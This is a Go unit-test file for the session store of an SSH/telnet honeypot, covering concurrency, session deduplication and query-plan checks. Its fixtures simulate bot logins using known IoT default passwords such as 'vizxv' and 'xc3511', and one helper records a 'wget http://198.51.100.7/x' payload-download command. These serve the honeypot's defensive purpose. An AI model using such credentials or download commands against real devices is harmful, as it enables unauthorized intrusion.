package store

import (
	"context"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestWALReaderDoesNotBlockOnWriteTx(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "master.db")
	st, err := Open(ctx, dbPath)
	if err != nil {
		t.Fatalf("open file store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s1",
		SID:           "wal-1",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		RemoteIP:      "203.0.113.10",
		StartTime:     now,
		EndTime:       now.Add(3 * time.Second),
		ClientVersion: "SSH-2.0-Test",
		Events: []ingest.Event{
			{TS: now, Kind: "exec", Input: "uname -a", Output: "SunOS sparky-t4\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest initial session: %v", err)
	}

	// Hold the single writer connection inside an uncommitted write transaction.
	tx, err := st.db.BeginTx(ctx, nil)
	if err != nil {
		t.Fatalf("begin write tx: %v", err)
	}
	defer func() { _ = tx.Rollback() }() //nolint:errcheck // test cleanup
	if _, err := tx.ExecContext(ctx, `INSERT OR REPLACE INTO master_meta (key, value) VALUES ('wal_lock_test', '1')`); err != nil {
		t.Fatalf("write inside tx: %v", err)
	}

	readCtx, cancel := context.WithTimeout(ctx, 2*time.Second)
	defer cancel()

	if stats, err := st.GetFrontPageStats(readCtx); err != nil || stats.TotalSessions != 1 {
		t.Fatalf("GetFrontPageStats blocked or failed during write tx: stats=%+v err=%v", stats, err)
	}
	if list, err := st.ListSessions(readCtx, &SessionFilter{InterestingOnly: true, Dedupe: true, Limit: 12}); err != nil || len(list) != 1 {
		t.Fatalf("ListSessions blocked or failed during write tx: len=%d err=%v", len(list), err)
	}
	if sess, err := st.GetSession(readCtx, id); err != nil || sess.ID != id {
		t.Fatalf("GetSession blocked or failed during write tx: sess=%+v err=%v", sess, err)
	}
	if hps, err := st.ListHoneypots(readCtx); err != nil || len(hps) != 1 {
		t.Fatalf("ListHoneypots blocked or failed during write tx: len=%d err=%v", len(hps), err)
	}
	if bots, err := st.ListPersonalitiesPage(readCtx, "newest", 20, 0); err != nil || len(bots) != 1 {
		t.Fatalf("ListPersonalitiesPage blocked or failed during write tx: len=%d err=%v", len(bots), err)
	}
}

func TestSupersessionDuplicateSamplesNotQuadratic(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	base := time.Now().UTC().Truncate(time.Second).Add(-2 * time.Hour)
	sharedSHA := strings.Repeat("a", 64)

	// Seed a distinct personality referencing the same sample SHA.
	_, _, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:     "s-other",
		SID:        "peer-1",
		Env:        "hisilicon-dvr",
		Hostname:   "hi3520d",
		OS:         "HiLinux",
		Arch:       "arm",
		User:       "root",
		AuthMethod: "telnet",
		Password:   "vizxv",
		RemoteIP:   "198.51.100.9",
		StartTime:  base,
		EndTime:    base.Add(time.Second),
		Events:     []ingest.Event{{TS: base, Kind: "cmd", Input: "cat /proc/cpuinfo"}},
		Samples: []ingest.Sample{
			{TS: base, SHA256: sharedSHA, Size: 64, Op: "read", Path: "/home/Admin/i"},
		},
	})
	if err != nil {
		t.Fatalf("ingest peer session: %v", err)
	}

	// Merge 25 repeated logins, each referencing the same SHA 10 times (250 refs total).
	const logins = 25
	const refsPerLogin = 10
	var mergedID string
	for i := range logins {
		ts := base.Add(time.Duration(i+1) * time.Minute)
		samples := make([]ingest.Sample, refsPerLogin)
		for j := range refsPerLogin {
			samples[j] = ingest.Sample{TS: ts, SHA256: sharedSHA, Size: 64, Op: "read", Path: "/home/Admin/i"}
		}
		id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:     "s-dvr",
			SID:        "loop-" + strconv.Itoa(i),
			Env:        "hisilicon-dvr",
			Hostname:   "hi3520d",
			OS:         "HiLinux",
			Arch:       "arm",
			User:       "root",
			AuthMethod: "telnet",
			Password:   "xc3511",
			RemoteIP:   "198.51.100.55",
			StartTime:  ts,
			EndTime:    ts.Add(2 * time.Second),
			Events:     []ingest.Event{{TS: ts, Kind: "cmd", Input: "enable"}},
			Samples:    samples,
		})
		if err != nil {
			t.Fatalf("ingest login %d: %v", i, err)
		}
		if mergedID == "" {
			mergedID = id
		} else if id != mergedID {
			t.Fatalf("login %d got id=%s, want merged %s", i, id, mergedID)
		}
	}

	var linkCount int
	if err := st.rdb.QueryRowContext(ctx, `SELECT count FROM personality_links WHERE reason = 'shared_sample' LIMIT 1`).Scan(&linkCount); err != nil {
		t.Fatalf("query shared_sample link: %v", err)
	}
	// With SHA deduplication, each merged login increments the link at most once
	// rather than once per accumulated sample_ref (which would be 3,250 here).
	if linkCount > logins {
		t.Fatalf("shared_sample link count = %d, want <= %d (quadratic sample_refs scan regression)", linkCount, logins)
	}
}

func TestListSessionAuthUsesIndexes(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	rows, err := st.rdb.QueryContext(ctx, `
		EXPLAIN QUERY PLAN
		SELECT local_id, ts, sid, remote_ip, user, method, secret, client_version, accepted
		FROM (
			SELECT id, local_id, ts, sid, remote_ip, user, method, secret, client_version, accepted
			FROM auth_attempts
			WHERE session_id = ?
			UNION
			SELECT id, local_id, ts, sid, remote_ip, user, method, secret, client_version, accepted
			FROM auth_attempts
			WHERE ? != '' AND sensor = ? AND hostname = ? AND sid = ?
			UNION
			SELECT id, local_id, ts, sid, remote_ip, user, method, secret, client_version, accepted
			FROM auth_attempts
			WHERE ? != '' AND remote_ip = ? AND ts BETWEEN ? AND ? AND hostname = ?
		)
		ORDER BY ts ASC, id ASC
		LIMIT 100`,
		"s1", "c1", "sensor1", "host1", "c1", "1.2.3.4", "1.2.3.4", 100, 200, "host1",
	)
	if err != nil {
		t.Fatalf("explain query plan: %v", err)
	}
	defer rows.Close() //nolint:errcheck // read-only query

	for rows.Next() {
		var id, parent, notused int
		var detail string
		if err := rows.Scan(&id, &parent, &notused, &detail); err != nil {
			t.Fatalf("scan plan: %v", err)
		}
		if strings.Contains(detail, "SCAN auth_attempts") {
			t.Fatalf("listSessionAuth fell back to full table scan: %s", detail)
		}
	}
	if err := rows.Err(); err != nil {
		t.Fatalf("iterate plan: %v", err)
	}
}

// openTestStore opens an in-memory store closed at the end of the test.
func openTestStore(t *testing.T) *Store {
	t.Helper()
	st, err := Open(t.Context(), "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})
	return st
}

// repeatLogin is the nth identical login by one bot, a second after the last.
func repeatLogin(base time.Time, n int) *ingest.SessionBundle {
	start := base.Add(time.Duration(n) * time.Second)
	return &ingest.SessionBundle{
		Sensor: "s1", SID: "repeat-" + strconv.Itoa(n), Env: "dragonflybsd", Hostname: "dfly-01",
		OS: "DragonFly BSD", Arch: "x86_64", User: "root", AuthMethod: "telnet", Password: "vizxv",
		RemoteIP: "203.0.113.77", StartTime: start, EndTime: start.Add(time.Second),
		Events: []ingest.Event{{TS: start, Kind: "cmd", Input: "wget http://198.51.100.7/x"}},
	}
}

func TestSupersessionStopsGrowingAtLimit(t *testing.T) {
	ctx := t.Context()
	st := openTestStore(t)
	base := time.Now().UTC().Truncate(time.Second).Add(-time.Hour)

	logins := make(map[string]int)
	for n := range maxMergedLogins + 5 {
		id, _, err := st.IngestSession(ctx, repeatLogin(base, n))
		if err != nil {
			t.Fatalf("ingest login %d: %v", n, err)
		}
		logins[id]++
	}
	if len(logins) != 2 || logins[MakeSessionID("s1", "repeat-0")] != maxMergedLogins {
		t.Errorf("logins per session = %v, want %d in the first and 5 in a second", logins, maxMergedLogins)
	}

	// The two halves are the same interaction, so listings still show one row,
	// including when the search matches both.
	for _, query := range []string{"", "wget"} {
		list, err := st.ListSessions(ctx, &SessionFilter{Query: query, Dedupe: true})
		if err != nil {
			t.Fatalf("ListSessions(%q): %v", query, err)
		}
		total := 0
		for _, sess := range list {
			total += sess.Repeats
		}
		if total != 2 {
			t.Errorf("ListSessions(%q) = %d rows covering %d sessions, want 2 sessions", query, len(list), total)
		}
	}
	if list, err := st.ListSessions(ctx, &SessionFilter{Query: "nosuchcommand", Dedupe: true}); err != nil || len(list) != 0 {
		t.Errorf("ListSessions(no match) = %d rows, err %v; want none", len(list), err)
	}
}

func TestSessionPreviewsReturnLatestInputsInOrder(t *testing.T) {
	ctx := t.Context()
	st := openTestStore(t)
	base := time.Now().UTC().Truncate(time.Second).Add(-time.Hour)
	bundle := repeatLogin(base, 0)
	bundle.Events = nil
	for i := range 6 {
		bundle.Events = append(bundle.Events, ingest.Event{TS: base.Add(time.Duration(i) * time.Second), Kind: "cmd", Input: "step " + strconv.Itoa(i)})
	}
	id, _, err := st.IngestSession(ctx, bundle)
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	previews, err := st.SessionPreviews(ctx, []string{id, "missing"}, 3)
	if err != nil {
		t.Fatalf("SessionPreviews: %v", err)
	}
	var got []string
	for _, ev := range previews[id] {
		got = append(got, ev.Input)
	}
	if want := "step 3,step 4,step 5"; strings.Join(got, ",") != want {
		t.Errorf("previews = %v, want %s", got, want)
	}
}

func TestHoneypotAuthCountsIncludeNewAttempts(t *testing.T) {
	ctx := t.Context()
	st := openTestStore(t)
	base := time.Now().UTC().Truncate(time.Second).Add(-time.Hour)
	if _, _, err := st.IngestSession(ctx, repeatLogin(base, 0)); err != nil {
		t.Fatalf("ingest: %v", err)
	}
	count := func() int64 {
		t.Helper()
		hosts, err := st.ListHoneypots(ctx)
		if err != nil || len(hosts) != 1 {
			t.Fatalf("ListHoneypots = %d hosts, err %v; want 1", len(hosts), err)
		}
		return hosts[0].TotalAuthAttempts
	}
	if got := count(); got != 1 {
		t.Fatalf("auth attempts = %d, want 1", got)
	}
	batch := &ingest.AuthBatch{Sensor: "s1", Hostname: "dfly-01", OS: "DragonFly BSD"}
	for i := range 3 {
		batch.Attempts = append(batch.Attempts, ingest.AuthAttempt{
			LocalID: int64(i + 1), TS: base, RemoteIP: "203.0.113.78", User: "root", Method: "password", Secret: "guess",
		})
	}
	if _, err := st.IngestAuthBatch(ctx, batch); err != nil {
		t.Fatalf("ingest auth: %v", err)
	}
	for range 2 { // the second call has nothing new to count
		if got := count(); got != 4 {
			t.Errorf("auth attempts = %d, want 4", got)
		}
	}
}

func TestRecentLiveEventsUsesIndexes(t *testing.T) {
	ctx := t.Context()
	st := openTestStore(t)

	queries := []struct {
		name string
		sql  string
	}{
		{
			name: "events",
			sql: `SELECT e.ts, e.kind, e.input, e.output, e.exit_code, e.session_id,
			             s.remote_ip, s.hostname, s.os, s.auth_method, s.client_version, s.local_addr
			      FROM events e
			      JOIN sessions s ON s.id = e.session_id
			      ORDER BY e.ts DESC, e.id DESC
			      LIMIT 40`,
		},
		{
			name: "request_records",
			sql: `SELECT ts, sensor, protocol, hostname, os, remote_ip, port, method, target, status,
			             disposition, user_agent, response_bytes, response_preview, session_sid
			      FROM request_records
			      ORDER BY ts DESC, id DESC
			      LIMIT 40`,
		},
		{
			name: "auth_attempts",
			sql: `SELECT ts, hostname, os, remote_ip, user, method, secret, client_version, accepted, session_id
			      FROM auth_attempts
			      ORDER BY ts DESC, id DESC
			      LIMIT 40`,
		},
		{
			name: "sessions",
			sql: `SELECT s.id, s.start_time, s.remote_addr, s.remote_ip, s.local_addr,
			             s.hostname, s.os, s.user, s.auth_method, s.client_version,
			             s.command_count, s.is_new_species, COALESCE(p.name, '')
			      FROM sessions s
			      LEFT JOIN personalities p ON p.hash = s.personality_hash
			      ORDER BY s.start_time DESC
			      LIMIT 40`,
		},
		{
			name: "sample_refs",
			sql: `SELECT r.ts, r.session_id, r.sha256, r.op, r.path, sm.size, s.remote_ip, s.hostname, s.os
			      FROM sample_refs r
			      JOIN sessions s ON s.id = r.session_id
			      LEFT JOIN samples sm ON sm.sha256 = r.sha256
			      ORDER BY r.ts DESC, r.id DESC
			      LIMIT 40`,
		},
		{
			name: "canary_hits",
			sql: `SELECT received_at, channel, token_type, memo, src_ip
			      FROM canary_hits
			      ORDER BY received_at DESC, id DESC
			      LIMIT 40`,
		},
	}

	for _, q := range queries {
		t.Run(q.name, func(t *testing.T) {
			rows, err := st.rdb.QueryContext(ctx, "EXPLAIN QUERY PLAN "+q.sql)
			if err != nil {
				t.Fatalf("explain %s: %v", q.name, err)
			}
			defer rows.Close() //nolint:errcheck // read-only query
			var plans []string
			for rows.Next() {
				var id, parent, notused int
				var detail string
				if err := rows.Scan(&id, &parent, &notused, &detail); err != nil {
					t.Fatalf("scan plan: %v", err)
				}
				plans = append(plans, detail)
			}
			if err := rows.Err(); err != nil {
				t.Fatalf("iterate plan: %v", err)
			}
			joined := strings.Join(plans, " | ")
			t.Logf("%s plan: %s", q.name, joined)
			if strings.Contains(joined, "USE TEMP B-TREE") {
				t.Errorf("%s fell back to temp B-tree sort: %s", q.name, joined)
			}
		})
	}
}
